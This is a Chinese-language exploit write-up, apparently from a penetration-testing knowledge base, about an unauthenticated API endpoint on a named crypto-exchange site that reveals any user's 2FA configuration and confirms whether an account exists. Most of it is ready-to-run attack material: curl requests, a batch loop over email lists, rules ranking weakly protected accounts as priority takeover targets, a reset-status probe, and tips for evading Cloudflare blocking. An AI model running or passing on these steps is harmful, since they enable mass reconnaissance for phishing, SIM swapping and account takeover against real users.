# app.bitradex.ai /v1/user/fa/user-items 未授权读取任意用户 2FA 绑定状态

## 结论

`/v1/user/fa/user-items` 是用户安全（2FA）服务的读接口，**完全没有鉴权**：
不带任何 `Authorization`/Cookie，仅凭 `email` 或 `mobile` 查询参数即可返回该用户的
二次认证配置项（`EMAIL` / `MOBILE` / `GA` / `PASSKEY` 的 `bind` / `enable`）。

同时，不存在的账号返回 `{"code":303,"msg":"用户不存在"}`，
所以该接口本身就是一个**精确的账号存在性 oracle**（按邮箱或手机号）。

严重度 medium：单条信息不构成接管，但可作为大规模筛选"弱 2FA 用户"的前置侦察，
直接服务定向钓鱼 / SIM 交换 / 凭证填充。

## 前置条件

1. 能直连 `app.bitradex.ai` 源站（不要用 `www` 前置，部分路径返回 444）。
2. 带浏览器 `User-Agent`（桌面 Chrome UA 即可；缺失时 Cloudflare 可能返回 456）。
3. **不需要**登录态、token、Cookie、验证码。
4. 需要目标注册邮箱或手机号。获取途径：
   - 同产品 `POST /v1/user/msg/doSendCode` 的 303/104 枚举（KB #591）
   - `/v1/user/detail?id=` 登录态 IDOR（KB #612）
   - 匿名可读对象存储里的客户端日志包（KB #597）

## 入口

```
GET https://app.bitradex.ai/v1/user/fa/user-items?email=<target-email>
GET https://app.bitradex.ai/v1/user/fa/user-items?mobile=<target-mobile>
```

同族接口（同样无鉴权）：

```
GET https://app.bitradex.ai/v1/user/fa/reset/pendingRecordCheck?email=<target-email>
```

## 复现

### 1) 正向：读取指定用户的 2FA 配置

```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" \
  'https://app.bitradex.ai/v1/user/fa/user-items?email=victim@example.com'
```

实测回显（形如）：

```json
{"code":0,
 "data":[
   {"type":"EMAIL","bind":1,"enable":1},
   {"type":"MOBILE","bind":0,"enable":0},
   {"type":"GA","bind":0,"enable":0},
   {"type":"PASSKEY","bind":1,"enable":1}
 ]}
```

### 2) 换第二个人：确认是逐用户真实配置，而不是静态默认值

```bash
curl -sk --noproxy '*' -A "$UA" \
  'https://app.bitradex.ai/v1/user/fa/user-items?email=victim2@example.com'
```

实测另一个真实账户返回 `EMAIL bind=1` / `GA bind=0` / `PASSKEY bind=0`，
与上一位用户不同 —— 证明是按用户查库，不是固定模板。

按手机号维度同理：

```bash
curl -sk --noproxy '*' -A "$UA" \
  'https://app.bitradex.ai/v1/user/fa/user-items?mobile=<11位手机号>'
# → {"code":0,"data":[...,{"type":"MOBILE","bind":1,...}]}
```

### 3) 阴性对照：账号枚举 oracle

```bash
curl -sk --noproxy '*' -A "$UA" \
  'https://app.bitradex.ai/v1/user/fa/user-items?email=zzz_nonexist_9931@example.com'
```

```json
{"code":303,"msg":"用户不存在"}
```

判定：
- `code:0` + data 数组 → 账号存在（并直接告诉你 2FA 状态）
- `code:303` → 账号不存在

### 4) 同族接口：安全项重置记录未鉴权

```bash
curl -sk --noproxy '*' -A "$UA" \
  'https://app.bitradex.ai/v1/user/fa/reset/pendingRecordCheck?email=victim2@example.com'
```

```json
{"code":0,"data":{"hasPending":false,"resetRecordId":null,"status":null}}
```

`hasPending:true` 意味着该账户正处在 2FA/密码重置审核流程中 ——
这是社工与接管窗口的额外信号。

### 5) 批量筛选弱 2FA 账户

```bash
UA='Mozilla/5.0 ... Chrome/131 ...'
while read -r e; do
  body=$(curl -sk --noproxy '*' -A "$UA" \
    "https://app.bitradex.ai/v1/user/fa/user-items?email=$e")
  echo "$e	$body"
  sleep 1
done < emails.txt
```

筛选规则（人工判断）：
- `GA.bind=0` 且 `PASSKEY.bind=0` 且 `EMAIL.bind=1`（或 `MOBILE.bind=1`）
  → 仅靠一次性验证码防护，账号接管门槛最低，优先级最高；
- `GA.bind=1` / `PASSKEY.bind=1` → 强防护，跳过；
- `code:303` → 无效账号，从字典中剔除。

## 判据小结

| 现象 | 含义 |
|---|---|
| HTTP 200 + `code:0` + `data:[{type,bind,enable}]` | 未授权读取成功 |
| HTTP 200 + `code:303` / `msg:"用户不存在"` | 账号不存在（枚举 oracle 有效） |
| HTTP 200 + `code:401` / `msg:"Token expire."` | 该路径已加鉴权，本条不适用 |
| HTTP 456 / 444 / 403 | Cloudflare 拦截：补浏览器 UA、直连源站、降低频率 |
| HTTP 404 | 路径/网关代次不同，重新从 Swagger 取路径 |

## 常见失败原因

1. **走了 `www.bitradex.ai` 前置**：部分 `/v1/user/*` 路径在 www 侧 444，必须直连 `app.bitradex.ai`。
2. **没带 User-Agent**：Cloudflare 返回 456（页面主体为空）。
3. **参数名写错**：只认 `email` / `mobile`，`phone`、`account` 等返回参数缺失。
4. **邮箱未 URL 编码**：`+`、空格等特殊字符导致参数被截断。
5. **频率过高**：连续快速请求会触发 Cloudflare 挑战，建议 ≥1s/请求。
6. **误判**：只发一个账号看到 `bind` 全 0 就下结论"未绑定"是错的，
   必须用第二个真实账号做差异对照，并用随机账号做 `code:303` 阴性对照。

## 关联

- 端点来源：本任务 finding#252（泄露的 biz-user-impl Swagger）。
- 同族账号枚举：KB #591 `doSendCode` 303/104 oracle。
- 手机号/邮箱获取：KB #612 `/v1/user/detail` IDOR、KB #597 S3 日志包 token 泄露。
